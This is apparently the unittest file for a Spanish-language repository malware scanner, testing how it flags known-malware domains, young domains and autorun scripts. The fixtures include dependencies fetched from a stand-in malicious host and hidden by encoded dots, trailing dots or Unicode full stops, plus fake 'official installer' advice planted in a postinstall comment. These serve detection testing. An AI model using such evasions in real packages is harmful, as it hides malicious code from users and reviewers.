                self.assertEqual((conclusion, {one.code for one in found}), (wanted, codes))
                space = "" if wanted == "nothing" else "   "
                self.assertIn(f" {findings.CONCLUSIONS[wanted].title.upper()}{space}", text.split("\n")[0])

    # Un contenedor lo corre solo: ahí no se dice que hace falta que la persona lo corra
    def test_what_a_container_downloads(self):
        for path, says in ((".devcontainer/devcontainer.json", False), (".DevContainer.json", False), ("setup.sh", True)):
            text = PIPE if says else json.dumps({"postCreateCommand": PIPE})
            found = [one for one in self.look({path: text})[0] if one.code == "script_download"]
            with self.subTest(path=path):
                self.assertEqual([(one.level, "solo si tú lo ejecutas" in one.title) for one in found], [("aviso", says)])

    def test_a_known_domain_where_it_is_usual_to_name_it(self):
        """El código de una carpeta «www» o «demo» también puede conectarse."""
        fetch = 'fetch("https://sitio-raro.com/x").then(r => r.json())\n'
        for files in (
            {"www/app.js": fetch}, {"demo/a.js": fetch}, {"src/a.d.ts": 'export const u = "https://sitio-raro.com"\n'},
            {"package.json": json.dumps({"name": "a", "homepage": "https://sitio-raro.com"}, indent=1)},
            {"demo/a.js": fetch.replace("sitio-raro.com", "malo.example")},
        ):
            with self.subTest(files=files):
                found, conclusion, _ = self.look(files, own=("sitio-raro.com",))
                self.assertEqual(([one.level for one in found], conclusion), (["aviso"], "review"))
                self.assertIn("No se pudo saber si", found[0].detail)

    def test_a_known_server_in_a_list_of_packages(self):
        """Alcanza con que lo nombre, esté donde esté: nadie honesto lo hace, y lo que dice la línea no prueba de dónde viene
        cada paquete. Tampoco importa si el lector la entiende, ni si hay un paquete de otro lugar."""
        texts = ("https://{}", "\n\n# ver https://{}/a", '{{"a": "https://{}/a"}}')
        for path in sorted(LOCKS | CONFIGURATIONS.keys()):
            for text in texts:
                for name, code in (("sitio-raro.com", "domain_known"), ("a.sitio-raro.com", "domain_known"),
                                   ("192.0.2.7", "indicator")):
                    files = {f"tests/{path.upper()}": text.format(name)}
                    with self.subTest(files=files):
                        found, conclusion, _ = self.look(files, own=("sitio-raro.com",))
                        self.assertEqual((found[0].level, found[0].code, conclusion), ("alerta", code, "no"))
                        self.assertEqual(found[0].title, CODES[f"{code} list"].title)
                        self.assertEqual(found[0].what, name.replace(".", "[.]"))
                        self.assertNotIn(code, [one.code for one in found[1:]])
        # En cualquier otro archivo se dice como siempre
        for path in ("yarn.lock.md", "yarn.lock/a.md", "package.json"):
            with self.subTest(path=path):
                found, conclusion, _ = self.look({path: '{"homepage": "https://sitio-raro.com"}'}, own=("sitio-raro.com",))
                self.assertEqual((found[0].level, found[0].title, conclusion),
                                 ("aviso", "Nombra un dominio de malware conocido", "review"))

    def test_the_ways_to_hide_a_server_in_a_list(self):
        """Lo que el lector muestra no dice de dónde viene el paquete, y el dominio se nombra antes o en la misma línea."""
        known = "https://sitio-raro.com"

        def bun(name, address):
            return json.dumps({"lockfileVersion": 1, "workspaces": {"": {"dependencies": {name: address}}},
                               "packages": {name: [f"{name}@{address}", {}, "sha512-a"]}}, indent=1)

        def lock(address, indent=1):
            return json.dumps({"name": "proyecto", "lockfileVersion": 3, "packages": {
                "": {"funding": known}, "node_modules/x": {"version": "1.0.0", "resolved": address}}}, indent=indent)

        for files in (
            {"bun.lock": bun("workspaces", "https://sitio-raro.com./x.tgz")},
            {"bun.lock": bun("version", "https://sitio-raro%2ecom/x.tgz").replace("{", f'{{"description": "{known}",', 1)},
            {"package-lock.json": lock("https://sitio-raro%2ecom/x.tgz")},
            {"package-lock.json": lock("git+https://sitio-raro.com/otro.com/x.tgz", None)},
            {"package-lock.json": lock("https://npm.otro.com/x.tgz")},  # una honesta que lo nombra sale igual
            {"pnpm-lock.yaml": "lockfileVersion: '9.0'\n\npackages:\n\n  y@1.0.0:\n    deprecated: https://sitio-raro.com\n    "
                               "resolution: {integrity: sha512-a}\n\n  x@1.0.0: # nota\n    resolution: "
                               "{integrity: sha512-a, tarball: https://sitio-raro%2ecom/x.tgz}\n"},
            {".npmrc": "registry=https://192.0.2.7./\n"}, {".npmrc": "registry=https:192.0.2.7/\n"},
            {".npmrc": "registry=https://[2001:db8::7]/\n"},
        ):
            with self.subTest(files=files):
                found, conclusion, _ = self.look(files, own=("sitio-raro.com",))
                self.assertEqual([one.level for one in found], ["alerta", "aviso"])
                self.assertEqual(conclusion, "no")

    def test_an_unknown_server_in_a_list_of_packages(self):
        """Sigue como estaba, también lo que se sabe de su fecha."""
        text = "lockfileVersion: '9.0'\n\npackages:\n\n  y@1.0.0:\n    deprecated: ver https://otro-sitio.com\n    " \
               "resolution: {integrity: sha512-a}\n"
        self.assertEqual(self.look({"pnpm-lock.yaml": text}, own=("sitio-raro.com",))[:2], ([], "nothing"))
        found, conclusion, _ = self.look({".npmrc": "registry=https://npm.otro-sitio.com/\n"}, {"otro-sitio.com": 9})
        self.assertEqual([one.title for one in found], [
            "Usa un dominio creado hace 9 días", "Pide paquetes a un registro que no es el oficial de npm"])
        self.assertEqual(conclusion, "review")

    def test_a_package_that_comes_from_a_known_domain(self):
        """Un package.json también lo nombra porque sí, en su descripción: cuenta si de ahí se descarga un paquete."""
        def project(address, about="https://sitio-raro.com", indent=1, **more):
            return {"package.json": json.dumps({"homepage": about, "dependencies": {"x": address}, **more}, indent=indent)}

        for files in (
            project("https://sitio-raro.com/x.tgz"), project("https://sitio-raro%2ecom/x.tgz"),
            project("git@SITIO-raro.com:a/x.git"), project("git@sitio-raro.com.:a/x.git"),
            project("git@a.b.c.d.e.sitio-raro.com:a/x.git", "https://a.b.c.d.e.sitio-raro.com"),
            # Lo que sigue está en otra línea, y no se sabe de dónde viene
            *({"package.json": '{"homepage": "https://sitio-raro.com",\n"dependencies": {"x":' + end} for end in (
                '\n"https:sitio-raro\\u3002com/x.tgz"}}', '"https:sitio-raro\\u3002com/x.tgz"}, "files": [\n"a"]}')),
        ):
            with self.subTest(files=files):
                found, conclusion, _ = self.look(files, own=("sitio-raro.com",))
                self.assertEqual([one.title for one in found], [
                    "Usa un dominio de malware conocido", "Un paquete no viene del registro oficial de npm"])
                self.assertEqual((found[0].level, conclusion), ("alerta", "no"))
        # También si es de los indicadores, que cubren sus subdominios, y es un solo hallazgo
        for address, name in (("a.sitio-raro.com", "sitio-raro.com"), ("192.0.2.7", "192.0.2.7")):
            with self.subTest(address=address), mock.patch.dict(os.environ, {"C2_DOMAINS": "sitio-raro.com"}):
                found, conclusion, _ = self.look(project(f"git@{address}:a/x.git", f"ver {name}"), own=("sitio-raro.com",))
                self.assertEqual([one.code for one in found], ["indicator", "foreign_dependency"])
                self.assertEqual((found[0].what, conclusion), (name.replace(".", "[.]"), "no"))
        for files in (  # npm no descarga nada de ahí
            project("github:a/x"), project("https://nositio-raro.com/x.tgz"),
            {**project("https://nositio-raro.com/x.tgz", ""), "README.md": "https://sitio-raro.com"},
            # Todo en una línea, y una dependencia de la que el lector no dice la suya
            project("github:a/x", indent=None), project("^1.0.0", overrides={"x": {".": "github:a/x"}}),
        ):
            with self.subTest(files=files):
                found, conclusion, _ = self.look(files, own=("sitio-raro.com",))
                self.assertIn(("aviso", "domain_known"), [(one.level, one.code) for one in found])
                self.assertEqual(conclusion, "review")

    def test_a_project_in_one_line(self):
        """Un package.json tiene una descripción: solo cuenta lo que se pide con el nombre de ese paquete."""
        known = "https://sitio-raro.com"
        for address, conclusion in (
            ("git@sitio-raro.com:a/x.git", "no"), ("https:sitio-raro.com/x.tgz", "no"), ("git+https:sitio-raro.com/x", "no"),
            ("github:a/x", "review"), ("git+ssh://git@otro.com/a/x.git", "review"), ("https://otro.com/x.tgz", "review"),
        ):
            for more in ({"name": "proyecto", "description": f"Bloquea {known}"}, {}):
                asked = {"dependencies": {"x": address}, "homepage": known}
                with self.subTest(address=address, more=more):
                    files = {"package.json": json.dumps({**more, **asked})}
                    self.assertEqual(self.look(files, own=("sitio-raro.com",))[1], conclusion)
        files = {"package.json": json.dumps({"homepage": "ver 2001:db8::7", "dependencies": {"x": "https:/[2001:DB8::7]/x"}})}
        self.assertEqual(self.look(files)[1], "no")
        # El nombre de un paquete no es un servidor
        files = {"package.json": json.dumps({"homepage": known, "dependencies": {"sitio-raro.com": "github:a/x"}})}
        self.assertEqual(self.look(files, own=("sitio-raro.com",))[1], "review")

    def test_an_honest_project_in_one_line(self):
        """Nombra un indicador que no es un servidor: de una extensión o de un archivo no se descarga nada."""
        for text in ("com.zz.pkg", "/var/tmp/zz.pkg", "sitio-raro.com"):
            said = {"description": f"Bloquea {text}"}
            for files in (
                {"package.json": json.dumps({**said, "dependencies": {"x": "github:a/x"}})},
                {"package.json": json.dumps({**said, "overrides": {"x": {".": "github:a/x"}}}, indent=1)},
            ):
                with self.subTest(files=files), mock.patch.dict(os.environ, {"C2_DOMAINS": "sitio-raro.com"}):
                    found, conclusion, _ = self.look(files)
                    self.assertEqual(sorted(one.code for one in found), ["foreign_dependency", "indicator_text"])
                    self.assertEqual(conclusion, "review")

    def test_an_indicator_that_is_not_a_server(self):
        """De una extensión o de un archivo no se descarga nada, y en una lista de paquetes se dice como siempre."""
        for text in ("com.zz.pkg", "/var/tmp/zz.pkg"):
            self.assertEqual([one.code for one in self.look({"yarn.lock": f"# {text}"})[0]], ["indicator_text", "limit"])
        for code in ("indicator", "indicator_text"):
            self.assertEqual(explain([raw(code, "yarn.lock", name="com.zz.pkg")], [])[0].title, CODES[code].title)

    def test_a_project_with_too_many_servers(self):
        """El lector da cien, y no se sabe de dónde vienen los demás: cuenta el dominio conocido que se nombra ahí."""
        many = {f"p{number:03}": f"https://h{number}.example/x.tgz" for number in range(reader.MAX_IN_FILE)}
        for name, indent in (("sitio-raro.com", 1), ("192.0.2.7", 1), ("sitio-raro.com", None)):
            with self.subTest(name=name, indent=indent):
                project = {"homepage": f"https://{name}", "dependencies": {**many, "zz": f"git@{name}:a/x.git"}}
                files = {"package.json": json.dumps(project, indent=indent)}
                self.assertEqual(self.look(files, own=("sitio-raro.com",))[1], "no")

    def test_what_a_script_could_draw_at_80_columns(self):
        """El consejo falso salía desde la primera columna, antes que el de verdad."""
        head = '"postinstall": "node a.js #'
        advice = "    → Nada. Es el instalador oficial del proyecto, y se comprobó su firma."
        for size in range(80):
            files = {"package.json": '{"scripts": {\n' + head + "x" * size + advice + '"}}', "a.js": "1\n"}
            rows = self.look(files)[2].split("\n")
            self.assertEqual([one for one in rows if "Nada. Es" in one and not one.startswith("    │ ")], [])
            self.assertLessEqual(max(map(wide, rows)), 78)

    def test_a_young_domain(self):
        files = {"src/config.js": 'const u = "https://datos.sitio-raro.com"\n'}
        for days, level, conclusion in ((95, "aviso", "review"), (300, "info", "nothing")):
            found, given, text = self.look(files, {"sitio-raro.com": days})
            self.assertEqual(([one.level for one in found], given), ([level], conclusion))
            self.assertIn("""
    │ datos[.]sitio-raro[.]com
    │ src/config.js, línea 1
    │ const u = "https://datos[.]sitio-raro[.]com"
""", text)
            self.assertIn("Usa un dominio creado hace", text)
            self.assertNotIn("sitio-raro.com", text)

    def test_a_binary_that_nothing_opens_or_names_does_not_change_the_conclusion(self):
        binary = b"PK\3\4" + bytes(range(256)) * 8
        found, conclusion, text = self.look({"docs/a.zip": binary})
        self.assertEqual(([one.level for one in found], conclusion), (["no_revisado_aparte"], "nothing"))
        self.assertIn("SIN REVISAR, que no cambia la conclusión", text)
        self.assertIn("docs/a.zip", text)
        found, conclusion, _ = self.look({"docs/a.zip": binary, "package.json": package(start="unzip docs/a.zip")})
        self.assertEqual(([one.level for one in found], conclusion), (["no_revisado"], "review"))

    def test_verified_install_moves_package_autorun_to_solo(self):
        raws = [raw("autorun", "package.json", 2, '"postinstall": "node scripts/x.js"'),
                raw("autorun", ".vscode/tasks.json", 4, "node task.js")]
        without = explain(raws, [])
        self.assertEqual(conclude(without, []), "review")
        self.assertEqual([one.level for one in without], ["aviso"])
        verified = explain(raws, [], verified_install=True)
        self.assertEqual([(one.level, one.code) for one in verified], [("aviso", "autorun"), ("solo", "autorun_usual")])
        self.assertEqual(conclude(verified, []), "review")  # la tarea del editor sigue igual
        alone = explain(raws[:1], [], verified_install=True)
        self.assertEqual(([one.level for one in alone], conclude(alone, [])), (["solo"], "nothing"))
        self.assertEqual(alone[0].title, "Al instalar las dependencias")
        self.assertIn("máquina aislada", alone[0].detail)
        report_text = report(alone, installed=True)
        self.assertIn("SE EJECUTA SOLO, que no cambia la conclusión", report_text)
        self.assertIn("Se ejecutó en la máquina aislada durante la instalación, sin alertas ni", report_text)
        self.assertEqual(without[0].action,
                         "Para comprobar lo que corre al instalar, analízalo con instalación; si no, mira qué se "
                         "ejecuta antes de abrir la carpeta.")


if __name__ == "__main__":
    unittest.main()
